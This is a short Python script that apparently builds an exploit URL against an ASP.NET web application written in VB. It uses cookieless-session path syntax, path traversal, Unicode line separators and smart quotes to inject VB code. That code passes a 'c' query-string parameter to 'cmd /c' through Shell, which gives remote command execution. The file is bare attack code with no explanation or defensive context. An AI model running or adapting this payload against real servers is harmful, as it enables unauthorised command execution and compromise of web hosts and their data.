LQ = "\u201c"
RQ = "\u201d"
U2028 = "\u2028"
TRAV = 8
BACK = 14
PAD = 42

def build(vb_lines, query, target_file):
    lines = [":" + RQ + ",1)", "#If P=0", "End Sub", "Shared Sub New"]
    lines += vb_lines
    lines += ["End Sub", "Sub R(__ctrl)", "#Const P=1", "#EndIf"]
    payload = U2028.join(lines)
    return ("/(X(A))/" + payload
            + "/..." * TRAV + "/" + target_file
            + "/" + "s" * PAD + "/..?" + "\\.." * BACK + "?" + query)

lines = [
    "Shell(" + LQ + "cmd" + RQ + " & Chr(32) & Chr(47) & "
    + LQ + "c " + RQ + " & HttpContext.Current.Request.QueryString(" + LQ + "c" + RQ + "),0)",
    "HttpContext.Current.Response.End",
]
